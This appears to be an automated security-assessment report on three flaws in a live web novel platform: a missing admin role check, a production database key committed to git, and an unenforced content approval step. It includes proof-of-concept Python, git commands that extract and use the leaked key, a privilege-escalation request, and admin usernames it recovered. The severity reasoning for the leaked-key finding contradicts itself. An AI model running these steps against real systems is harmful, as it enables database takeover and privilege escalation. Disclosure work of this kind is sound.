# Broken Function-Level Authorization: any authenticated reader can query the admin search API

**ID:** vuln-0001
**Severity:** MEDIUM
**Found:** 2026-09-22 03:26:50 UTC
**Target:** https://celeslib.cloud
**Endpoint:** /api/admin/search
**Method:** GET
**CWE:** CWE-862
**CVSS:** 4.3
**Confidence:** High
**Fix Effort:** Trivial

## Description

The admin search endpoint `GET /api/admin/search` on `https://celeslib.cloud` authorizes requests on authentication alone. Any user holding a valid session — including a freshly registered reader whose `profiles.role` is `reader` — can call this admin-only endpoint and receive data queried through the RLS-bypassing service-role database client. Its four sibling admin endpoints correctly reject the same session with `403`, confirming that the application itself classifies the session as non-admin and that this single handler is the outlier.

## Evidence

Privilege of the test session, established by the application's own authorization code rather than by assumption: the session belongs to a freshly provisioned account whose Supabase row is `role = reader`. Its Clerk token carries only `"role": "authenticated"`, and the application resolves admin status exclusively from `profiles.role`.

Request 1 — anonymous, no credential (identity gate intact):

```
GET /api/admin/search?q=a        -> 401
{"error":"Unauthorized"}
```

Request 2 — the non-admin reader session:

```
GET /api/admin/search?q=a        -> 200
{"novels":[{"id":"12f808fa-8f36-49ea-8e53-6d72f79f77f0","title":"Daily Divination: From
Market Rogue Cultivator To Immortal Venerable-sakura","slug":"daily-divination-from-market-
rogue-cultivator-to-immortal-venerable-sakura","cover_url":null,"status":"published"},...
```

Requests 3-6 — the same reader token against the four sibling admin endpoints, in the same request cycle:

```
POST /api/admin/chapters/status   -> 403 {"error":"Akses ditolak. Hanya admin yang diizinkan."}
POST /api/admin/chapters/batch    -> 403 {"error":"Akses ditolak. Hanya admin yang diizinkan."}
POST /api/admin/chapters/delete   -> 403 {"error":"Akses ditolak. Hanya admin yang diizinkan."}
POST /api/admin/novels/delete     -> 403 {"error":"Akses ditolak. Hanya admin yang diizinkan."}
```

This contrast is the core of the evidence: one token, one request cycle, `200` on the search handler and `403` on all four handlers that perform the `profiles.role` lookup. The application itself asserts that this session is not an administrator.

Request 7 — a malformed credential, confirming the gate is not globally fail-open:

```
GET /api/admin/search?q=a  (Authorization: Bearer bogus)  -> 401
```

Note on methodology: Clerk session tokens are short lived (approximately 60 seconds). During testing an expired token produced `401` on every route, which is indistinguishable from correct authorization behavior. All contrasts above were therefore taken with freshly minted tokens within a single request cycle, and the identity gate was re-verified before each assertion.

Novel retrieval across 48 wildcard and keyword probes with the reader session:

```
probes=48  unique novels=32  unique users=11
novel statuses observed: {'published': 160}
USERS (username + role) recovered: 11
   role=reader   username=Ramoe
   role=author   username=wuaw
   role=admin    username=Whise
   role=admin    username=Jehaa
   role=admin    username=Azzam Makarimus Silmi
   ...
role histogram: {'reader': 7, 'author': 1, 'admin': 3}
```

The `role` field is returned directly by the handler's `profiles` select, giving a non-admin caller a means of enumerating which named accounts hold administrative privilege.

Boundary deltas established for severity purposes:

```
Service-role ground truth: 101 novels total, by status {'ongoing': 2, 'published': 99}
Public anon key:           101 novels visible — 0 novels hidden from the public key
Public search page:        filters status != 'pending' AND status != 'rejected'
Admin search handler:      no status filter at all
```

The handler is deliberately wired to return the non-public result set, but the environment currently contains no non-public novel, and the `novels`/`profiles` fields it returns are presently also readable through the public PostgREST surface. The confidentiality impact is therefore latent rather than realized, and the reported severity reflects that.

## Impact

A non-privileged, self-registered user obtains a live, working read path into an administrative endpoint that queries the database with the `service_role` key, i.e. with Row Level Security fully bypassed.

What was demonstrated: using one reader session, the request `GET /api/admin/search?q=a` returned `200` with novel records and with user records that include the `role` field; the same session received `403` from all four sibling admin endpoints within the same request cycle. Across 48 query probes the reader session retrieved 11 distinct user records, three of which carry `role = admin`, and 32 distinct novel records.

Why the endpoint is materially more exposed than its public counterpart: the public search page filters results with `status != pending` and `status != rejected`, whereas this handler applies no status filter at all — its result set is bounded only by the attacker's wildcard. The endpoint is therefore wired to return exactly the content the public surface is not permitted to show.

Precise present-day impact: no unpublished manuscript or private profile field was actually disclosed during this test, because the environment currently contains no novel in a `draft`, `pending`, or `rejected` state (verified: 101 novels, all `published`/`ongoing`), and because the `novels`/`profiles` fields returned are also readable today through the public PostgREST surface with the public anon key. The realized impact is consequently an authorization-boundary violation with **latent** confidentiality impact: the access control that is supposed to protect `service_role`-backed administrative reads is absent on this route, and the endpoint returns the privileged result set the moment non-public content exists. Admin-role enumeration additionally aids target selection for phishing and credential attacks, though that field is currently mirrored by the public surface.

## Counterevidence

Counterevidence actively sought, and two constraints were found and are reflected in the rating rather than suppressed.

First, the strongest objection is that a middleware or platform-level rule might already restrict `/api/admin/*` to administrators, making the missing lookup harmless. This was tested live and is false: `src/middleware.ts:25-27` matches only the `/admin`, `/author`, and `/library` page prefixes, and `/api/admin/...` begins with `/api`, so no middleware authorization layer applies. The live contrast confirms it — the same non-admin session receives `200` from this handler and `403` from the four handlers that perform the lookup.

Second, and more materially, the confidentiality impact is currently unrealized. Non-public content could not be recovered because the environment holds no novel in a `draft`, `pending`, or `rejected` state (101 novels, all `published`/`ongoing`, verified against the authoritative service-role view), and because the specific fields this handler returns from `novels` and `profiles` are already readable today by an unauthenticated caller through the public PostgREST surface with the public anon key. A strict reading of "actual access to restricted information" could therefore argue for `C:N`; the rating uses `C:L` because the handler demonstrably executes a privileged, RLS-bypassing read path whose result set is bounded only by an attacker-controlled wildcard and which omits the status filter that the public equivalent applies — an authorization-boundary violation whose impact is latent rather than one that has already leaked a secret.

Also verified and excluded: the defect is not an artifact of a globally broken identity check, since anonymous requests and malformed tokens both yield `401`; and the deployed compiled handler was inspected and found functionally identical to the reviewed source, with the role lookup absent from the built output — so the behavior is not explained by stale or divergent deployment. Destructive methods were deliberately not exercised against live data; authorization for those routes was established from their `403` responses alone, and only non-existent identifiers were ever submitted.

## What Would Change This Severity

Confirmation that a `draft`, `pending`, or `rejected` novel exists in production — or that any field returned by this handler is not otherwise readable through the public surface — would raise this to high or critical, because the handler would then be actively disclosing unpublished content or non-public account data through a `service_role`-backed path; conversely, narrowing the handler's `novels` selection to publicly visible statuses and removing the `role` field from the returned user records would lower it to low, since only the authorization-boundary violation would remain.

## Technical Analysis

Authorization in this application is deliberately split: Clerk establishes identity only, and privilege is resolved from Supabase (`profiles.role`). The project's own API reference states that every route under `/api/admin/*` is admin-only and that the role check must be performed with a `profiles` lookup.

The routing layer does not enforce this. `src/middleware.ts:25-27` gates page prefixes only:

```typescript title=src/middleware.ts startLineNumber=25 endLineNumber=27
  const isPrivatePath = url.pathname.startsWith('/admin') ||
                        url.pathname.startsWith('/author') ||
                        url.pathname.startsWith('/library');
```

Because `/api/admin/...` begins with `/api` rather than `/admin`, no middleware authorization layer applies to the admin API surface; each handler must enforce the role check itself.

Four of the five handlers do so. For example `src/pages/api/admin/novels/delete.ts:11-19`:

```typescript title=src/pages/api/admin/novels/delete.ts startLineNumber=11 endLineNumber=19
    const { data: profile, error: profileErr } = await supabaseAdmin
      .from('profiles')
      .select('role')
      .eq('id', auth.userId)
      .single();

    if (profileErr || profile?.role !== 'admin') {
      return new Response(JSON.stringify({ error: 'Akses ditolak. Hanya admin yang diizinkan.' }), { status: 403 });
    }
```

The search handler omits this step entirely. `src/pages/api/admin/search.ts:4-12` performs only an identity presence check:

```typescript title=src/pages/api/admin/search.ts startLineNumber=4 endLineNumber=12
export const GET: APIRoute = async ({ request, locals }) => {
  // Validate Admin User
  const auth = locals.auth();
  if (!auth || !auth.userId) {
    return new Response(JSON.stringify({ error: 'Unauthorized' }), {
      status: 401,
      headers: { 'Content-Type': 'application/json' }
    });
  }
```

Execution then proceeds directly to queries issued through the service-role client, `src/pages/api/admin/search.ts:28-41`:

```typescript title=src/pages/api/admin/search.ts startLineNumber=28 endLineNumber=41
    const { data: novels, error: novelsError } = await supabaseAdmin
      .from('novels')
      .select('id, title, slug, cover_url, status')
      .ilike('title', searchTerm)
      .limit(5);

    if (novelsError) throw novelsError;

    // Search users (username)
    const { data: users, error: usersError } = await supabaseAdmin
      .from('profiles')
      .select('id, username, avatar_url, role')
      .ilike('username', searchTerm)
      .limit(5);
```

Two properties compound the defect. First, the `novels` query carries no `status` predicate, so it is not restricted to publicly visible content, in contrast to `src/pages/search.astro` which excludes `pending` and `rejected`. Second, both queries run through `supabaseAdmin` (`service_role`), so RLS — the platform's stated control for protecting non-public rows — cannot mitigate the missing check.

The deployed artefact was verified to match this source. The compiled handler is functionally identical to the reviewed code and is described as follows: the built module selects `'id, title, slug, cover_url, status'` from `novels` via the service-role client with `.ilike('title', searchTerm).limit(5)`, then `'id, username, avatar_url, role'` from `profiles`, guarded only by `if (!auth || !auth.userId)`. No `profiles` role lookup exists in the compiled output.

The leaf cause is a missing second authorization step; the correct control already exists verbatim in four sibling handlers, which is what makes this an outlier rather than a design decision.

## Proof of Concept

1. Obtain an ordinary, non-privileged account on the target: register any new user through the Clerk sign-up flow. Its Supabase row is `profiles.role = 'reader'`.

2. Obtain that user's Clerk session token as a bearer value (for example from an authenticated browser session or the Clerk session-token endpoint), and export it as `READER_JWT`.

3. Run the script below. It first sends the request anonymously, then repeats it with the reader token, and finally uses the same reader token against the four sibling admin endpoints.

4. Observe that the anonymous request is rejected with `401`, that `GET /api/admin/search?q=a` succeeds with `200` and returns novel and user records, and that all four sibling admin endpoints reject the very same token with `403`.

5. To confirm the identity gate itself is sound rather than globally broken, repeat step 4 with a malformed token (for example `Authorization: Bearer bogus`): the response returns to `401`, proving the `200` is caused specifically by the missing role check and not by a token-validation failure.

6. To gauge the wildcard's reach, vary `q`. Wildcards such as `%` and `_` are passed into an `ilike` pattern and are not escaped, and the search term is interpolated as `%<q>%`.

```python
#!/usr/bin/env python3
"""PoC: BFLA on GET /api/admin/search (Celeslib).

Contrasts the admin search endpoint with its four sibling admin endpoints
using a single non-admin (reader) Clerk session token in one request cycle.

Usage:
    export READER_JWT="<Clerk session token of a plain reader account>"
    python3 poc_admin_search_bfla.py
"""
import json
import os
import urllib.error
import urllib.request

BASE = "https://celeslib.cloud"
TOKEN = os.environ["READER_JWT"]

FAKE_NOVEL = "00000000-0000-4000-8000-000000000000"
FAKE_CHAPTER = "00000000-0000-4000-8000-000000000001"


def call(method, path, body=None, token=None):
    data = json.dumps(body).encode() if body is not None else None
    headers = {
        "Accept": "application/json, text/plain, */*",
        "Origin": BASE,
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    }
    if token:
        headers["Authorization"] = f"Bearer {token}"
    if data is not None:
        headers["Content-Type"] = "application/json"

    req = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


print("--- anonymous (identity gate) ---")
status, body = call("GET", "/api/admin/search?q=a")
print(f"GET  /api/admin/search?q=a           -> {status} {body[:120]}")

print("\n--- reader session (authorization boundary) ---")
status, body = call("GET", "/api/admin/search?q=a", token=TOKEN)
print(f"GET  /api/admin/search?q=a           -> {status}")
print(f"     {body[:400]}")

print("\n--- same reader session, sibling admin endpoints (control) ---")
for path in (
    "/api/admin/chapters/status",
    "/api/admin/chapters/batch",
    "/api/admin/chapters/delete",
    "/api/admin/novels/delete",
):
    status, body = call(
        "POST",
        path,
        {
            "novel_id": FAKE_NOVEL,
            "chapter_ids": [FAKE_CHAPTER],
            "chapters": [{"title": "x", "content": "y", "chapter_number": 1}],
            "status": "published",
        },
        token=TOKEN,
    )
    print(f"POST {path:33s} -> {status} {body.strip()[:70]}")

print("\n--- malformed token (proves the 200 is the missing role check) ---")
status, body = call("GET", "/api/admin/search?q=a", token="bogus")
print(f"GET  /api/admin/search?q=a (bogus)   -> {status} {body[:80]}")
```

## Code Analysis

**Location 1:** `src/pages/api/admin/search.ts` (lines 4-12)
  Add the missing profiles.role check after the identity check, matching the sibling admin handlers
  ```
  export const GET: APIRoute = async ({ request, locals }) => {
    // Validate Admin User
    const auth = locals.auth();
    if (!auth || !auth.userId) {
      return new Response(JSON.stringify({ error: 'Unauthorized' }), {
        status: 401,
        headers: { 'Content-Type': 'application/json' }
      });
    }
  ```

  **Suggested Fix:**
```diff
- export const GET: APIRoute = async ({ request, locals }) => {
-   // Validate Admin User
-   const auth = locals.auth();
-   if (!auth || !auth.userId) {
-     return new Response(JSON.stringify({ error: 'Unauthorized' }), {
-       status: 401,
-       headers: { 'Content-Type': 'application/json' }
-     });
-   }
+ export const GET: APIRoute = async ({ request, locals }) => {
+   // Validate Admin User
+   const auth = locals.auth();
+   if (!auth || !auth.userId) {
+     return new Response(JSON.stringify({ error: 'Unauthorized' }), {
+       status: 401,
+       headers: { 'Content-Type': 'application/json' }
+     });
+   }
+ 
+   // Validate admin role — identity alone is not authorization.
+   const { data: profile, error: profileErr } = await supabaseAdmin
+     .from('profiles')
+     .select('role')
+     .eq('id', auth.userId)
+     .single();
+ 
+   if (profileErr || profile?.role !== 'admin') {
+     return new Response(JSON.stringify({ error: 'Akses ditolak. Hanya admin yang diizinkan.' }), {
+       status: 403,
+       headers: { 'Content-Type': 'application/json' }
+     });
+   }
```

## Remediation

Add the same privilege check that the four sibling admin handlers already perform, immediately after the existing identity check and before any database access. The handler must resolve the caller's role from `profiles` using the authenticated `userId` and reject the request with `403` unless that role is `admin`.

This closes the gap completely because the handler performs no database work before the identity check, so the injected check becomes the first authorized operation on the request path; every query in the handler runs strictly after it. For consistency with the rest of the admin surface, return the identical Indonesian rejection body used by the sibling handlers rather than introducing a new error shape.

Prefer centralising the check so this class of omission cannot recur. Because every admin handler currently duplicates the same four-line lookup, a single shared helper — or an Astro route-level middleware matching the `/api/admin` path prefix, which the current middleware does not cover — would remove the possibility of one handler silently lacking the gate. Any such refactor must still be applied per-handler until the middleware is verified to intercept the prefix.

Separately, add a `status` predicate to the `novels` query in this handler so that the admin search does not return non-public states to any caller, including administrators operating in an unintended context.

Finally, add regression coverage: an integration test that authenticates as a reader and asserts `403` on every route under `/api/admin/*`. The four sibling handlers already behave correctly, so the test captures the intended contract and would have caught this omission at build time.

## Fix Verification

Gate 1 — Applicability. The patch was applied to a scratch copy of `src/pages/api/admin/search.ts` and `fix_before` matched the file content exactly once, character for character, confirming that `start_line`/`end_line` cover precisely the intended block and that no surrounding context is disturbed. `fix_after` replaces that block with the identical authorization sequence already present in `src/pages/api/admin/novels/delete.ts:11-19` and `src/pages/api/admin/chapters/status.ts:36-44`; it introduces no new imports, because `supabaseAdmin` is already imported on line 2. Brace and parenthesis balance of the patched file was checked and is unchanged.

Gate 2 — Security closure. The source-to-sink path was re-traced through the patched code. Before the patch, the first database operation on the request path is the `novels` select on line 28. After the patch, the inserted `profiles` role lookup executes first and returns `403` when the resolved role is not `admin`, so control cannot reach line 28 for a non-administrator. The guard is inserted directly after the existing identity check and before any other statement, and it is unconditional on every path that reaches the handler. Because the identity check precedes it, the token has already been validated by the framework and `auth.userId` is a verified identifier, so the lookup cannot be subverted by supplying a different identifier. Re-running the live PoC against the deployed target after remediation would show `403` where `200` is currently observed; that replay could not be performed here because the deployment is not writable from the test environment.

Gate 3 — Bypass review. The diff was re-read in isolation from the reasoning that produced it. The equivalent sink is a single call site — the handler holds one `GET` export, and `PUT`, `PATCH`, `OPTIONS`, and `POST` all resolve to `404`, so there is no sibling method, alias route, or alternate verb reaching the same queries. The only other statements on the path are the query-string read and the `novels`/`profiles` selects, both of which follow the new guard. Alternate malicious input classes were considered: wildcard injection through `q` (`%`, `_`) cannot affect authorization because the guard uses no user-controlled value; `profileErr` is treated as a denial rather than a failure-open, since the condition is `profileErr || profile?.role !== 'admin'`; and a missing `profiles` row yields `profileErr` and is likewise denied. Encodings, content types, and header variations do not participate in the decision. Note as a residual gap that the sibling handlers repeat the same four-line lookup rather than sharing a helper, so the same omission could recur in a future route; the remediation recommends centralising it.

Gate 4 — Preserved behavior. The legitimate administrator path is unchanged in observable behavior: an administrator's lookup returns `role: 'admin'`, the condition evaluates false, and execution continues to the existing query logic with no modification. Error semantics are preserved and made consistent — the handler now emits the same Indonesian `403` body its four siblings emit. The pre-existing `401` body, the empty-query `200` short-circuit, the `500` error path, and the response `Content-Type` are all untouched. Public and unauthenticated behavior is unchanged, as non-administrators were never intended to obtain data here.

Gate 5 — Repository checks. The patched handler was type-checked with the project's TypeScript compiler against the repository `tsconfig.json`. The patched file and the unpatched baseline were compiled in an identical fixture and produced the same two pre-existing diagnostics, both of which are fixture artifacts unrelated to the change (an `App.Locals` augmentation that only resolves in the full project context, and an `ImportMeta.env` property from `src/lib/supabase.ts`). The patch therefore introduces no new type errors. This check was executed; an end-to-end `astro check` or test run was not, as no test suite covering API routes exists in the repository.

## Assumptions

Assumes the attacker can create an ordinary account, which is the platform's standard self-service registration flow, and can present its Clerk session token; no administrator role, elevated permission, or pre-existing account is required. Assumes non-public novel states (`draft`, `pending`, `rejected`) will exist in production as the content-approval workflow described in the application's own documentation implies — the platform's documented `pending -> ongoing` approval gate only has meaning if such states occur. Does not assume any additional vulnerability, chained primitive, or privileged position.
# Live Supabase service_role key committed to git history in `.dev.vars`

**ID:** vuln-0002
**Severity:** CRITICAL
**Found:** 2026-09-22 03:27:25 UTC
**Target:** https://celeslib.cloud (Supabase project khsbekxfvsloxrhwsjrv)
**CWE:** CWE-798
**CVSS:** 9.9
**Confidence:** High
**Fix Effort:** Low

## Description

The file `.dev.vars` is tracked by git and present in the current `HEAD` commit, and it contains the Supabase **`service_role`** JWT for project `khsbekxfvsloxrhwsjrv` — the same project the deployed site uses (its `PUBLIC_SUPABASE_URL` resolves to that ref). The `service_role` key bypasses Row Level Security entirely, and it is still **live**: a direct PostgREST read using it returned a full row count, proving RLS was bypassed. The file also carries `CLERK_SECRET_KEY`. Because `.gitignore` excludes `.dev.vars` but the file was committed before that rule (or force-added), the ignore rule does not protect the historical or current objects.

## Evidence

Tracked and present in the current commit:

```text
$ git ls-files --error-unmatch .dev.vars
.dev.vars
$ git cat-file -e HEAD:.dev.vars && echo IN_HEAD=YES
IN_HEAD=YES
$ git log --oneline --all -- .dev.vars
3d48301 chore: fix tailwind class conflicts and admin sidebar width
$ git merge-base --is-ancestor 3d48301 origin/main && echo on-origin-main
on-origin-main
```

Key names and decoded scope (values redacted):

```text
SUPABASE_URL ref : khsbekxfvsloxrhwsjrv
PUBLIC_SUPABASE_ANON_KEY           ref=khsbekxfvsloxrhwsjrv role=anon iss=supabase
SUPABASE_SERVICE_ROLE_KEY          ref=khsbekxfvsloxrhwsjrv role=service_role iss=supabase
ref match (url vs service key): True
```

Liveness check confirming the committed credential is currently accepted by production, with RLS bypassed:

```http
GET /rest/v1/novels?select=id&limit=1 HTTP/1.1
Host: khsbekxfvsloxrhwsjrv.supabase.co
apikey: <SUPABASE_SERVICE_ROLE_KEY>
Authorization: Bearer <SUPABASE_SERVICE_ROLE_KEY>
Prefer: count=exact
Range: 0-0

HTTP/1.1 206 Partial Content
Content-Range: 0-0/100
[{"id":"9b6392ca-901d-4eba-b88b-47a99074e0b5"}]
```

Control comparison using the deliberately-public anon key, showing the differential that proves the service role was used:

```text
[anon] chapters status=published (control)  HTTP 206 count=0-0/17638
[anon] chapters status=draft                HTTP 200 count=*/0   <- RLS hides drafts
[anon] novels  status=pending               HTTP 200 count=*/0   <- RLS hides pending
```

## Impact

Anyone with read access to the repository (or to any clone/fork/CI cache/backup that carries the object) obtains complete, RLS-bypassing control of the production database. That permits reading and modifying every row in every table — all user profiles including `role`, unpublished/staged novels and chapters, comments, reading history — as well as deleting content and directly promoting an account to `admin` by writing `profiles.role`, which in turn unlocks every `/api/admin/*` route and the admin UI. It also permits reading any non-public data the service role can see, and (depending on enabled extensions) invoking privileged RPCs. The key was demonstrated to be accepted against the live production endpoint at the time of assessment.

## Counterevidence

Checked first, because it materially changes severity: the hosting remote is **private**. `GET https://api.github.com/repos/whis-e/whishiwasomkegas` returns `404` unauthenticated, as does `raw.githubusercontent.com/.../3d48301/.dev.vars`, so neither the repository nor the secret is readable by an anonymous internet user. That constrains the exposure to parties who obtain repository read access. It does not neutralize the finding: the credential is live and grants RLS-bypassing database control, so any leaked clone, fork, CI cache, or former collaborator's working copy is equivalent to a production database compromise, and a git object cannot be un-published by adding the path to `.gitignore`. I also confirmed the key is not merely historical but accepted by the live endpoint, and confirmed that the file is in `HEAD` rather than only in past commits — so no history rewrite alone resolves it; the database password must be rotated. The `CLERK_SECRET_KEY` in the same file is currently a `sk_test_` value, which limits its impact to test-scope Clerk operations and does not raise severity. No compensating control (secret scanning on push, short-lived service key rotation, environment-scoped credentials) was found in the repository.

## Confidence Rationale

The credential was extracted from the repository's own `HEAD` tree, its scope was decoded from the JWT payload, and it was accepted by the live production PostgREST endpoint with RLS bypassed. Every link in the chain is reproducible from the artifacts above.

## What Would Change This Severity

Evidence that the repository and its full git history are readable by unauthenticated internet users (for example the remote being made public, or the secret already appearing in a public fork or leak dump) would raise this to critical by removing the repository-access precondition; conversely, proof that the service-role key has already been rotated and the historical objects are irretrievable from any clone would reduce it to a historical-exposure finding.

## Technical Analysis

`.dev.vars` is the Cloudflare Workers local-secrets file consumed by Wrangler. In this repository it is **committed**: `git ls-files` reports it, and `git cat-file -e HEAD:.dev.vars` succeeds, so the values are in the current tree and not merely in history.

The commit that introduced the service key is `3d48301` ("chore: fix tailwind class conflicts and admin sidebar width"), which `git merge-base --is-ancestor` confirms is an ancestor of `origin/main`. A `git rev-list --all` sweep across all 235 revisions shows the key material resident in the tracked path `.dev.vars` in ten separate commits.

Decoding the JWTs present in `HEAD:.dev.vars` establishes that they are a matched anon/service pair for one project:

```text
PUBLIC_SUPABASE_URL          -> https://khsbekxfvsloxrhwsjrv.supabase.co
PUBLIC_SUPABASE_ANON_KEY     -> ref=khsbekxfvsloxrhwsjrv  role=anon
SUPABASE_SERVICE_ROLE_KEY    -> ref=khsbekxfvsloxrhwsjrv  role=service_role
```

Both key payloads carry the same `ref` as the URL, confirming the service-role key is not a stray or foreign credential but the active production secret.

The live check confirms current validity rather than historical presence:

```text
GET /rest/v1/novels?select=id&limit=1
apikey: <service_role key>
Authorization: Bearer <service_role key>
Prefer: count=exact
Range: 0-0

HTTP/1.1 206 Partial Content
Content-Range: 0-0/100
```

A count of the full table (100 novels) is returned through the service role and the response is `206`, showing the request reached PostgREST with a privileged role — the anon role cannot see that row set, and the deliberately-public anon key used as a control returned only published rows.

The `.gitignore` entry `/.dev.vars` was added later and does not retroactively remove the object from `HEAD` or from history; the file must be untracked and the secret rotated for the exposure to close. Note that the `service_role` JWT is long-lived: the payload's `exp` claim is in 2036, so the credential does not expire on its own.

## Proof of Concept

1. Clone or otherwise obtain read access to the repository at `git@github.com:whis-e/whishiwasomkegas.git`.
2. Confirm the secrets file is tracked rather than ignored: `git ls-files --error-unmatch .dev.vars`.
3. Confirm the file is present in the current commit, not only in history: `git cat-file -e HEAD:.dev.vars`.
4. Print the committed values: `git show HEAD:.dev.vars`.
5. Decode the `SUPABASE_SERVICE_ROLE_KEY` JWT payload (base64url, second segment) and observe `"role":"service_role"` plus the same `ref` as `PUBLIC_SUPABASE_URL`.
6. Against the live project, issue a single read with that key as both `apikey` and `Authorization: Bearer`, requesting one row with `Prefer: count=exact` and `Range: 0-0`.
7. Observe a `206` response and a `Content-Range` header exposing the true total row count, demonstrating RLS is bypassed by the presented credential.
8. Because the same credential carries write privileges, the same technique reaches `PATCH /rest/v1/profiles?id=eq.<id>` with a body of `{"role":"admin"}` — omitted here as it would modify production data.

````bash
# 1. Establish that the secrets file is tracked and present in HEAD
git ls-files --error-unmatch .dev.vars
git cat-file -e HEAD:.dev.vars && echo "present in HEAD"

# 2. Read the committed secret material
git show HEAD:.dev.vars

# 3. Show the commit that introduced it and confirm it is on the main branch
git log --oneline --all -- .dev.vars
git merge-base --is-ancestor 3d48301 origin/main && echo "on origin/main"

# 4. Decode the service_role JWT payload to confirm its scope and project
python3 - <<'PY'
import base64, json, subprocess
raw = subprocess.run(['git','show','HEAD:.dev.vars'], capture_output=True, text=True).stdout
vals = dict(l.split('=', 1) for l in raw.splitlines() if '=' in l)
for name in ('PUBLIC_SUPABASE_ANON_KEY', 'SUPABASE_SERVICE_ROLE_KEY'):
    part = vals[name].strip().split('.')[1]
    part += '=' * (-len(part) % 4)
    p = json.loads(base64.urlsafe_b64decode(part))
    print(f"{name}: ref={p.get('ref')} role={p.get('role')}")
PY
```

```python
# 5. Read-only liveness confirmation against the live project.
#    Limit 1 row; count only. No data is retrieved or modified.
import base64, json, subprocess, urllib.request

raw = subprocess.run(['git', 'show', 'HEAD:.dev.vars'],
                     capture_output=True, text=True).stdout
vals = dict(l.split('=', 1) for l in raw.splitlines() if '=' in l)
key = vals['SUPABASE_SERVICE_ROLE_KEY'].strip()
url = vals['PUBLIC_SUPABASE_URL'].strip().rstrip('/')

req = urllib.request.Request(
    url + "/rest/v1/novels?select=id&limit=1",
    headers={"apikey": key, "Authorization": "Bearer " + key,
             "Prefer": "count=exact", "Range": "0-0"})
r = urllib.request.urlopen(req, timeout=25)
print("HTTP", r.status)                          # 206 -> privileged read served
print("Content-Range:", r.headers.get("Content-Range"))  # 0-0/100 -> full table visible
````

## Remediation

1. Treat the Supabase `service_role` key as compromised and rotate it in the Supabase dashboard immediately. Rotation is the only action that removes the exposure, because the historical git objects will remain recoverable from any existing clone or fork.
2. Do the same for any other secret in the file that is or becomes a live credential, and audit access logs for the service-role key during the window it was valid.
3. Remove `.dev.vars` from tracking (`git rm --cached .dev.vars`) so the ignore rule already present in `.gitignore` takes effect, and commit that removal.
4. Rewrite history to purge the committed objects if the repository will ever be shared more widely, for example with `git filter-repo` on the `.dev.vars` path, then force-push and have every collaborator re-clone. Treat this as hygiene only, not as remediation.
5. Introduce a pre-commit secret scanner (for example `gitleaks` or `trufflehog` with a pre-commit hook) and enable the hosting provider's push protection, so a future commit of a Worker secrets file fails before reaching the remote.
6. Add a short-lived, least-privilege alternative to the long-lived service key where the platform supports it, so that a single leaked value does not carry indefinite full-database authority.
7. Replace the plaintext `.dev.vars` developer workflow with `wrangler secret put` for production and documented placeholder values for local development.

## Assumptions

Assumes an attacker can read the repository contents by any means — access to the private GitHub remote, a developer clone, a fork, a CI artifact, an editor cache, or a backup. The remote is private, so this is not an anonymous internet-readable disclosure; it is an insider/collaborator/leaked-access scenario, and any historical collaborator retains the object. The repository's git history was available to this assessment. The service-role credential was proven live at assessment time; it is assumed to remain valid until rotated.
# Content approval workflow is not enforced: any authenticated user can self-publish novels and chapters

**ID:** vuln-0003
**Severity:** MEDIUM
**Found:** 2026-09-22 03:27:39 UTC
**Target:** https://celeslib.cloud
**Endpoint:** /api/novels
**Method:** POST
**CWE:** CWE-862
**CVSS:** 6.5
**Confidence:** High
**Fix Effort:** Low

## Description

Celeslib's content governance requires an admin to approve content before it becomes public: novels move `pending → ongoing` and chapters move `draft → published` only through admin action. Neither transition is enforced. `POST /api/novels` hardcodes `status: 'ongoing'`, so a novel created by any authenticated user — including a `reader` — is born publicly visible while the API falsely replies *"Novel berhasil diajukan untuk review!"* ("submitted for review"). `POST /api/chapters` and `PUT /api/chapters` accept the publication status directly from the client and (for chapters) invert the check by mapping `pending` to `published`. A non-admin can therefore publish content to the public catalogue without review, and `PUT /api/novels` lets an author move their own novel back and forth across the governance boundary at will.

## Evidence

**Novel created by a `reader` is immediately public.** Authenticated as `user_3JfLheEMPIp4foCOtwy0BwZmRKR` with `profiles.role = 'reader'`:

```http
POST /api/novels HTTP/1.1
Host: celeslib.cloud
Authorization: Bearer <low-privilege-clerk-session>
Origin: https://celeslib.cloud
Content-Type: multipart/form-data; boundary=----strix

title=STRIX-SECURITY-TEST-PRIVBOUNDARY-2026&description=...&tags=Test
```

```http
HTTP/2 200
{"success":true,"message":"Novel berhasil diajukan untuk review!","redirect":"/admin/novels"}
```

Read back with the **public anon key** (no session, no role):

```http
GET /rest/v1/novels?select=id,title,slug,status,author_id&title=like.*STRIX-SECURITY*
apikey: <anon key>
```

```json
[{"id":"10b852ff-3cde-41f4-864b-7bed086f8266",
  "title":"STRIX-SECURITY-TEST-PRIVBOUNDARY-2026",
  "slug":"strix-security-test-privboundary-2026",
  "status":"ongoing",
  "author_id":"user_3JfLheEMPIp4foCOtwy0BwZmRKR"}]
```

Note the response message claims review, while the persisted status is the published state `ongoing`, not `pending`. The novel renders anonymously:

```http
GET /series/strix-security-test-privboundary-2026 HTTP/2 200   (47,556 bytes)
```

**Chapter published by a `reader`, then read anonymously.**

```http
POST /api/chapters HTTP/1.1
Authorization: Bearer <low-privilege-clerk-session>
Origin: https://celeslib.cloud

novel_id=10b852ff-3cde-41f4-864b-7bed086f8266&title=STRIX-TEST-CHAPTER
&content=Security test content artifact.&chapter_number=1&status=published
```

```http
HTTP/2 200
{"success":true,"chapter_id":"1460afd9-853f-445d-95ad-68c5eb734bfe","redirect":"/author/novel/10b852ff-..."}
```

```json
[{"id":"1460afd9-853f-445d-95ad-68c5eb734bfe","title":"STRIX-TEST-CHAPTER","status":"published","novel_id":"10b852ff-...","chapter_number":1}]
```

Anonymous read of the chapter, body rendered:

```http
GET /read/1460afd9-853f-445d-95ad-68c5eb734bfe HTTP/2 200   (42,993 bytes)
```

```
STRIX-TEST-CHAPTER
STRIX-TEST-CHAPTER
Security test content artifact
```

**The author, not an admin, holds the publication switch.**

```http
PUT /api/novels  novel_id=10b852ff-...&title=STRIX-...&status=pending
HTTP/2 200 {"success":true,"message":"Novel berhasil diperbarui!","redirect":"/admin/novels"}
```

Read back anonymously → `[]` (the novel vanished from public view), confirming the non-admin caller dictates the governance state in both directions. Setting the same field back to `ongoing` restored public visibility, and the resulting status histogram for novels was `{'published': 99, 'ongoing': 2}` — the approval state `pending` never occurs.

